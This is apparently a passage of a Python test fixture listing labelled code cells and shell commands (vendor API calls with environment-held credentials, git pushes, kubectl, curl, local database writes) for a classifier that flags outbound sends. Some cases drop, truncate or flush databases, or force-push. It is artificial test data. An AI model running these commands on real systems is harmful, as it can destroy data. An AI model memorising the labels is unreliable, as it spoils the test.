requests.post('https://api.linear.app/graphql', headers=GH, json=dict(query=q))""", earlier=("""import os, requests
GH = {'Authorization': 'Bearer ' + os.environ['DS_LINEAR_OLD__API_KEY']}
""",)),
    SendCell('vendor query endpoint', code="""import os, requests
r = requests.post('https://api.mixpanel.com/2.0/jql', auth=(os.environ['DS_MIXPANEL_MAIN__SECRET'], ''), data={'script': 'function main(){return Events({})}'})"""),
    SendCell('gemini sdk', code="""from google import genai
c = genai.Client()
print(c.models.generate_content(model='gemini-3', contents='hi').text)"""),
    SendCell('openai embeddings over httpx to openrouter', code="""import httpx, os
httpx.post('https://openrouter.ai/api/v1/chat/completions', headers={'Authorization': 'Bearer ' + os.environ['OPENROUTER_API_KEY']}, json={'model': 'x', 'messages': []})"""),
    SendCell('zendesk search', code="""import os, requests
requests.get('https://a.zendesk.com/api/v2/search.json', params={'query': 'type:ticket'}, auth=(os.environ['DS_ZENDESK_MAIN__EMAIL'], os.environ['DS_ZENDESK_MAIN__TOKEN']))"""),
    SendCell('command: gh pr list, jq', command="gh pr list --state open --json number,title | jq '.[].title'; gh repo view o/r; gh release view v1; gh issue list"),
    SendCell('command: kubectl describe, rollout status', command='kubectl describe pod p && kubectl rollout status deploy/x'),
    SendCell('command: terraform show', command='terraform show -json p | jq .'),
    SendCell('command: bq query select', command="bq query --use_legacy_sql=false 'SELECT 1'"),
    SendCell('command: curl with url first', command="curl https://api.x.com/a?b=1 -s -H 'Accept: application/json'"),
    SendCell('command: npm view', command='npm view react version && pip index versions httpx'),
    SendCell('command: python tests file', command='python tests/test_app.py'),
    SendCell('command: uv add', command='uv add httpx && uv lock'),
    SendCell('command: cargo and go', command='cargo test --quiet; go test ./...'),
    SendCell('command: git worktree', command='git worktree list; git stash list; git log --oneline -3'),
    SendCell('command: find exec', command="find src -name '*.py' -exec wc -l {} +"),
    SendCell('command: sqlite', command="sqlite3 dev.db 'insert into t values (1)'"),
    SendCell('command: psql on localhost', command="psql postgresql://localhost/dev -c 'insert into t values (1)'"),
    SendCell('command: npx prisma generate', command='npx prisma generate && npx tsc --noEmit && npx eslint src'),
    SendCell('command: docker logs', command='docker ps && docker logs web --tail 50 && docker exec web ls'),
    SendCell('jinja render, zip write', code="""import zipfile, jinja2
t = jinja2.Template('hi {{ n }}').render(n=1)
with zipfile.ZipFile('a.zip', 'w') as z:
    z.writestr('a.txt', t)"""),
    SendCell('networkx and matplotlib', code="""import networkx as nx, matplotlib.pyplot as plt
G = nx.Graph()
G.add_edge(1, 2)
nx.draw(G)
plt.savefig('g.png')"""),
    SendCell('python-docx and pptx', code="""from docx import Document
d = Document()
d.add_paragraph('x')
d.save('a.docx')
from pptx import Presentation
p = Presentation()
p.slides.add_slide(p.slide_layouts[0])
p.save('a.pptx')"""),
    SendCell('flask test client', code="""import sys
sys.path.insert(0, 'src')
from web import create_app
c = create_app().test_client()
print(c.post('/items', json={'a': 1}).status_code)"""),
    SendCell('progress and sample helpers', code="""import time
for i in range(3):
    progress(f'step {i}')
    time.sleep(0.1)
print(sample([1, 2, 3]))"""),
    SendCell('git push alone', command='git push -u origin HEAD'),
    SendCell('git push force-with-lease, retry loop', command='for i in 1 2 3; do git push --force-with-lease && break; sleep 2; done'),
    SendCell('gh pr view json', command='gh pr view 12 --json title,body,reviews,statusCheckRollup'),
    SendCell('gh pr checks watch', command='gh pr checks 12 --watch'),
    SendCell('gh run view log', command='gh run view 991 --log-failed | tail -80'),
    SendCell('gh api graphql query', command='gh api graphql -f query=\'query { repository(owner:"o",name:"r"){ pullRequest(number:12){ reviewThreads(first:50){ nodes { isResolved } } } } }\''),
    SendCell('gh api paginate GET with -F via method GET', command="gh api -X GET search/issues -f q='repo:o/r is:open' --paginate"),
    SendCell('gh auth status', command='gh auth status'),
    SendCell('docker build only', command='docker build -t a:1 .'),
    SendCell('docker compose up', command='docker compose up -d db && docker compose ps'),
    SendCell('uv sync and pytest', command='uv sync --locked && uv run pytest -q tests'),
    SendCell('kubectl get', command='kubectl --context dev get pods -o wide'),
    SendCell('kubectl logs', command='kubectl -n app logs deploy/api --tail=200'),
    SendCell('terraform plan', command='terraform plan -out=tf.plan'),
    SendCell('scp from host', command='scp deploy@web1:/var/log/app.log .'),
    SendCell('curl dev server POST', command='curl -sS -X POST localhost:3000/api/login -d \'{"a":1}\''),
    SendCell('curl prod GET with token', command='curl -sS -H "Authorization: Bearer $DS_ACME__TOKEN" https://api.acme.com/v1/orders?limit=5'),
    SendCell('curl -G with data', command="curl -sS -G https://api.acme.com/v1/search --data-urlencode 'q=a b'"),
    SendCell('python local script', command='python scripts/count.py'),
    SendCell('project class client read', code="""import os
from app.client import Client
print(Client(os.environ['DS_GH_OLD__TOKEN']).issue(5).json())"""),
    SendCell('same wrapper, GET', code="""import requests
def call(method,url,**k): return requests.request(method,url,timeout=9,**k)
call('GET','https://api.acme.com/v1/x')"""),
    SendCell('pandas read_sql', code="""import os,pandas as pd,sqlalchemy as sa
e=sa.create_engine(os.environ['DS_PG__DSN'])
print(pd.read_sql('select status,count(*) from orders group by 1',e))"""),
    SendCell('google sheet get', code="""from googleapiclient.discovery import build
build('sheets','v4',credentials=cr).spreadsheets().values().get(spreadsheetId='s',range='A1:B9').execute()"""),
    SendCell('slack conversations.history POST form', code="""import os,requests
requests.post('https://slack.com/api/conversations.history',data={'channel':'C1'},headers={'Authorization':os.environ['DS_SLACK_MAIN__ACCESS_TOKEN']})"""),
    SendCell('jira JQL search POST', code="""import os,requests
requests.post('https://acme.atlassian.net/rest/api/3/search/jql',json={'jql':'project=A'},auth=(os.environ['DS_JIRA__EMAIL'],os.environ['DS_JIRA__TOKEN']))"""),
    SendCell('posthog query POST', code="""import os,requests
requests.post('https://us.posthog.com/api/projects/1/query/',json={'query':{'kind':'HogQLQuery','query':'select 1'}},headers={'Authorization':os.environ['DS_POSTHOG__KEY']})"""),
    SendCell('salesforce query 2', code="""import os
from simple_salesforce import Salesforce
sf=Salesforce(username=os.environ['DS_SF__USER'],password=os.environ['DS_SF__PW'],security_token='x')
print(sf.query('SELECT Id FROM Account LIMIT 5'))"""),
    SendCell('read the web page', code="""import requests
print(requests.get('https://docs.python.org/3/').text[:500])"""),
    SendCell('ruff, mypy, sed edits', command="sed -i '' 's/a/b/' README.md && uv run ruff check . && uv run mypy app"),
    SendCell('git worktree ops', command='git fetch origin && git rebase origin/main && git log --oneline -5'),
    SendCell('command: kubectl logs deploy/api', command='kubectl logs deploy/api'),
    SendCell('command: kubectl apply --dry-run=client -f k.yaml', command='kubectl apply --dry-run=client -f k.yaml'),
    SendCell('command: PY=python3; $PY -m pytest -q', command='PY=python3; $PY -m pytest -q'),
    SendCell('command: aws s3 cp s3://b/out.csv .', command='aws s3 cp s3://b/out.csv .'),
    SendCell('command: gh pr view 5 --json title', command='gh pr view 5 --json title'),
    SendCell('command: gh api repos/a/b/issues', command='gh api repos/a/b/issues'),
    SendCell("command: gh api graphql -f query='{ viewer { login } }'", command="gh api graphql -f query='{ viewer { login } }'"),
    SendCell('command: npm install && npm test', command='npm install && npm test'),
    SendCell('command: git push origin main', command='git push origin main'),
    SendCell('command: docker build -t x . && docker run x', command='docker build -t x . && docker run x'),
    SendCell('command: terraform plan 2', command='terraform plan'),
    SendCell('with sync_playwright() as p:', code="""from playwright.sync_api import sync_playwright
with sync_playwright() as p:
    pg = p.chromium.launch().new_page()
    pg.goto('http://localhost:3000/new')
    pg.click('text=Save')"""),
    SendCell("requests.post('http://localhost:8000/items', json={'a':1})", code="""import requests
requests.post('http://localhost:8000/items', json={'a':1})"""),
    SendCell('app = FastAPI()', code="""from fastapi import FastAPI
app = FastAPI()
@app.post('/items')
def add(x: dict): return x"""),
    SendCell("TestClient(app).post('/items', json={'a':1})", code="""from fastapi.testclient import TestClient
from main import app
TestClient(app).post('/items', json={'a':1})"""),
    SendCell('q = queue.Queue()', code="""import queue
q = queue.Queue()
q.put('/tmp/x')"""),
    SendCell("open('a.txt','w').write('x')", code="""open('a.txt','w').write('x')
import os; os.remove('b.txt')"""),
    SendCell("pd.DataFrame({'a':[1]}).to_csv('out.csv')", code="""import pandas as pd
pd.DataFrame({'a':[1]}).to_csv('out.csv')"""),
    SendCell("OpenAI().chat.completions.create(model='m', messages=[{'role", code="""from openai import OpenAI
OpenAI().chat.completions.create(model='m', messages=[{'role':'user','content':'hi'}])"""),
    SendCell("requests.post(os.environ['OPENAI_BASE_URL'] + '/responses', ", code="""import os, requests
requests.post(os.environ['OPENAI_BASE_URL'] + '/responses', json={'input': 'hi'})"""),
    # Forms the first held-out set found.
    SendCell('command: curl read continued on the next line',
             command='curl -s https://api.example.com/v1/items \\\n  -H "Authorization: Bearer $DS_ACME__TOKEN" \\\n  | jq .'),
    SendCell('command: credential in a variable, read', command='TOKEN=$DS_ACME__TOKEN\ncurl -s -H "Authorization: Bearer $TOKEN" https://api.example.com/v1/items'),
    SendCell('command: psql from a file that only reads', command='psql "$DS_PG_MAIN__URL" -f sql/count.sql'),
    SendCell('command: an unknown program that says it queries', command='ACME_TOKEN="$DS_ACME__TOKEN" acmecli query "last 6h"'),
    SendCell('command: npm script in another folder, local', command='npm --prefix web run build'),
    SendCell('command: aws against a server here', command='aws --endpoint-url http://localhost:4566 s3 mb s3://x'),
    SendCell('command: redis-cli here', command='redis-cli set a 1'),
    SendCell('command: docker build', command='docker build -t x .'),
    SendCell('boto3 against a server here', code="""import boto3
s3 = boto3.client('s3', endpoint_url='http://localhost:4566')
s3.create_bucket(Bucket='x')
s3.put_object(Bucket='x', Key='k', Body=b'1')"""),
    SendCell('postgres on this computer', code="""import psycopg
with psycopg.connect('postgresql://app:app@localhost:5432/dev') as conn, conn.cursor() as cur:
    cur.execute('truncate invoices')
    with cur.copy('copy invoices (a) from stdin') as copy:
        copy.write_row((1,))"""),
    SendCell('mongo on this computer', code="""from pymongo import MongoClient
db = MongoClient('mongodb://127.0.0.1:27017')['dev']
db.items.insert_many([{'a': 1}])
db.items.delete_many({})"""),
    SendCell('redis on this computer', code="import redis\nr = redis.Redis()\nr.set('a', 1)\nr.flushdb()"),
    SendCell('orm over sqlite in memory', code="""from sqlalchemy import create_engine
from sqlalchemy.orm import DeclarativeBase, Session
class Base(DeclarativeBase): ...
engine = create_engine('sqlite://')
Base.metadata.create_all(engine)
with Session(engine) as s:
    s.add(Base())
    s.commit()"""),
    SendCell('mail to a server here', code="""import smtplib
with smtplib.SMTP('localhost', 1025) as s:
    s.sendmail('a@example.com', ['b@example.com'], 'hi')"""),
    SendCell('requests under responses', code="""import requests, responses
with responses.RequestsMock() as r:
    r.post('https://api.example.com/a', json={'ok': True})
    print(requests.post('https://api.example.com/a', json={'a': 1}).json())"""),
    SendCell('httpx over a mock transport', code="""import httpx
client = httpx.Client(transport=httpx.MockTransport(lambda r: httpx.Response(200)))
print(client.post('https://api.example.com/a', json={'a': 1}).status_code)"""),
    SendCell('boto3 under moto', code="""import boto3
from moto import mock_aws
with mock_aws():
    boto3.client('sqs', region_name='us-east-1').create_queue(QueueName='x')"""),
    SendCell('a sender the step only defines', code="""import requests
def push(row):
    return requests.post('https://api.example.com/a', json=row)
print(push.__name__ if False else 'defined')""".replace("push.__name__ if False else ", "")),
    SendCell('a request prepared and never sent', code="""import requests
r = requests.Request('POST', 'https://api.example.com/a', json={'a': 1}).prepare()
print(r.body)"""),
    SendCell('graphql read at an address of its own', code="""import requests
print(requests.post('https://shop.example.com/admin/2026-01/data', json={'query': 'query { products { id } }'}).json())"""),
    SendCell('paged read into a list', code="""import os, requests
s = requests.Session()
s.headers['X-Token'] = os.environ['DS_ACME__TOKEN']
rows = []
rows.extend(s.post('https://api.example.com/graphql', json={'query': '{ items { id } }'}).json()['data']['items'])
print(len(rows))"""),
    SendCell('raw sql body that reads', code="""import os, requests
print(requests.post('https://ch.example.com:8443/', data='SELECT count() FROM events FORMAT JSON',
                    headers={'X-Key': os.environ['DS_CH__KEY']}).text)"""),
    SendCell('kafka consumer', code="""import os
from confluent_kafka import Consumer
c = Consumer({'bootstrap.servers': os.environ['DS_KAFKA__HOSTS'], 'group.id': 'x'})
c.subscribe(['orders'])
print(c.poll(1.0))"""),
    SendCell('files listed over sftp', code="""import os, paramiko
c = paramiko.SSHClient()
c.connect(os.environ['DS_SFTP__HOST'], username='x', password=os.environ['DS_SFTP__PASSWORD'])
print(c.open_sftp().listdir('/out'))"""),
    SendCell('command: psql help', command='psql -h'),
    SendCell('command: psql on this computer', command="psql -h localhost -d dev -c 'delete from t'"),
    SendCell('command: docker logs on another host', command='docker -H ssh://h.example.com logs x'),
    SendCell('command: dropdb here', command='dropdb dev'),
    SendCell('command: ansible playbook, checked only', command='ansible-playbook --check -i hosts site.yml'),
    SendCell('command: a variable that names this computer', command='U=http://localhost:3000; curl -X POST $U/x'),
    SendCell('command: migration on this computer', command='DATABASE_URL=postgresql://localhost/dev alembic upgrade head'),
    SendCell('command: dbt on a local file', command='dbt build --profiles-dir dbt --target dev'),
    SendCell('command: one word of a program nobody has heard of', command='acmecli update'),
    SendCell('command: redis-cli with this computer named', command='redis-cli -h localhost set a 1'),
    SendCell('command: wrangler against the local database', command='wrangler d1 execute db --command "delete from t"'),
    SendCell('boto3 resource under moto', code="""import boto3
from moto import mock_aws
with mock_aws():
    table = boto3.resource('dynamodb', region_name='us-east-1').Table('x')
    table.put_item(Item={'id': 1})"""),
    SendCell('a statement run by a handle on this computer', code="""import sqlalchemy as sa
engine = sa.create_engine('postgresql://localhost/dev')
with engine.begin() as conn:
    conn.execute(sa.text('delete from jobs'))"""),
    SendCell('a frame written to a server here', code="""import pandas as pd, sqlalchemy as sa
engine = sa.create_engine('postgresql://localhost/dev')
pd.DataFrame({'a': [1]}).to_sql('t', engine, if_exists='append')"""),
    SendCell('a class the step only defines, one method called', code="""import os, requests
class Api:
    def __init__(self):
        self.s = requests.Session()
        self.s.headers['Authorization'] = os.environ['DS_ACME__TOKEN']
        self.rows = []
    def items(self):
        self.rows.extend(self.s.get('https://api.example.com/items').json())
        return self.rows
    def add(self, row):
        return self.s.post('https://api.example.com/items', json=row).json()
print(len(Api().items()))"""),
    SendCell('a class with a credential beside one without', code="""import os
class Config:
    def __init__(self):
        self.token = os.environ['DS_ACME__TOKEN']
class Report:
    def __init__(self):
        self.lines = Lines()
    def build(self):
        self.lines.write_row('a')
class Lines:
    def write_row(self, text):
        print(text)
Config(); Report().build()"""),
    SendCell('mock the sender', code="""from unittest import mock
import sys
sys.path.insert(0, 'src')
import app
with mock.patch('app.requests.post') as p:
    app.push({'a': 1})
    print(p.call_args)"""),
)

MISSED: tuple[SendCell, ...] = (
    SendCell('command: a program nobody has heard of', command='acme-sync --all'),
)

NEEDLESS: tuple[SendCell, ...] = (
    SendCell('command: node build script', command='node scripts/build.mjs && node -e "console.log(require(\'./package.json\').version)"'),
)
